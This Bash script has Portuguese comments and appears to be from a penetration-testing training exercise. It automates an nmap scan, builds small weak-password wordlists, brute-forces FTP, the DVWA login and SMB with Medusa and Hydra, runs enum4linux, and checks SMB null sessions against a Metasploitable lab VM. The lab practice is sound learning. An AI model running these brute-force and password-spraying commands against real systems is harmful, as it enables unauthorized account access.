#!/bin/bash

# Cores para deixar a saída mais bonita no terminal
VERDE='\033[0;32m'
SEM_COR='\033[0m'

# Alvo definido (ex: sua máquina Metasploitable)
ALVO="192.168.56.102"

# Cria uma pasta para salvar os resultados caso ela não exista
mkdir -p docs/resultados
mkdir -p wordlists

echo -e "${VERDE}[+] Iniciando testes automatizados para o alvo: $ALVO${SEM_COR}"

# 1. Varredura de porta com nmao
echo -e "\n${VERDE}[*] Executando varredura...${SEM_COR}"
nmap -sV -o docs/resultados/varredura_porta.txt -p 21,22,80,445,139 $ALVO
echo "Resultado salvo em docs/resultados/varredura_porta.txt"

# 2. Criação wordlist de usuários comuns
echo -e "\n${VERDE}[*] Criando usuários comuns...${SEM_COR}"
echo -e "user\nmsfadmin\nadmin\nroot" | tee wordlists/usuarios_comuns.txt
echo "Resultado salvo em wordlists/usuarios_comuns.txt"

# 3. Criação wordlist de senhas fracas
echo -e "\n${VERDE}[*] Criando senhas fracas...${SEM_COR}"
echo -e "password\nola123\n123456\nmsfadmin" | tee wordlists/senhas_fracas.txt
echo "Resultado salvo em wordlists/senhas_fracas.txt"

# 4. Descobrir credenciais válidas cobinando listas (wordlists)
echo -e "\n${VERDE}[*] Executando force brute...${SEM_COR}"
medusa -h $ALVO -U wordlists/usuarios_comuns.txt -P wordlists/senhas_fracas.txt -M ftp -t 4 | tee docs/resultados/force_brute_ftp_output.txt
echo "Resultado salvo em docs/resultados/force_brute_ftp_output.txt"

# 5. Simular ataque force brute a aplicação web com http Medusa
echo -e "\n${VERDE}[*] Medusa atacando...${SEM_COR}"
medusa -h $ALVO -U wordlists/usuarios_comuns.txt -P wordlists/senhas_fracas.txt -M http \ -m PAGE:'/dvwa/login.php' \ -m FORM:'username="USER"&password="PASS"&Login=Login' \ -m 'FAIL=Login failed' -t 4 | tee docs/resultados/force_brute_http_Medusa-output.txt
echo "Resultado salvo em docs/resultados/force_brute_http_Medusa_output.txt"

# 6. Simular ataque force brute a aplicação web com http Hydra
echo -e "\n${VERDE}[*] Hydra atacando...${SEM_COR}"
hydra -L wordlists/usuarios_comuns.txt -P wordlists/senhas_fracas.txt $ALVO http-form-post "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" | tee docs/resultados/force_brute_http_Hydra_output.txt
echo "Resultado salvo em docs/resultados/force_brute_http_Hydra_output.txt"

# 7. Enumeração completa do alvo
echo -e "\n${VERDE}[*] Enumerando alvo...${SEM_COR}"
enum4linux -a $ALVO | tee docs/resultados/enum4_alvo_output.txt
echo "Resultado salvo em docs/resultados/enum4_alvo_output.txt"

# 8. Enumeração lista de usuários do alvo
echo -e "\n${VERDE}[*] Enumerando usuarios...${SEM_COR}"
enum4linux -U $ALVO | grep -i "user:" | cut -d '[' -f 2 | cut -d ']' -f 1 | tee wordlists/usuarios_alvo.txt
echo "Resultado salvo em wordlists/usuarios_alvo.txt"

# 9. Simular ataque Password Spraying via Medusa e smbnt
echo -e "\n${VERDE}[*] Medusa spraying...${SEM_COR}"
medusa -h $ALVO -U wordlists/usuarios_alvo.txt -P wordlists/senhas_fracas.txt -M smbnt -t 2 | tee docs/resultados/spray_output.txt
echo "Resultado salvo em docs/resultados/spray_output.txt"

# 10. Teste rápido de nulidade no SMB
echo -e "\n${VERDE}[*] Verificando sessão nula no SMB...${SEM_COR}"
smbclient -L "//$ALVO" -N | tee docs/resultados/smb_null.txt
echo "Resultado salvo em docs/resultados/smb_null.txt"

# 11. Teste de listagem de compartilhamentos com usuário (exemplo)
echo -e "\n${VERDE}[*] Testando login com usuário msfadmin...${SEM_COR}"
# O comando abaixo usa echo para passar a senha "msfadmin" automaticamente para o smbclient
echo "msfadmin" | smbclient -L "//$ALVO" -U "msfadmin" | tee docs/resultados/smb_msfadmin.txt
echo "Resultado salvo em docs/resultados/smb_msfadmin.txt"

echo -e "\n${VERDE}[+] Scripts concluídos com sucesso! Verifique as pasta 'docs/resultados' e 'wordlists'.${SEM_COR}"
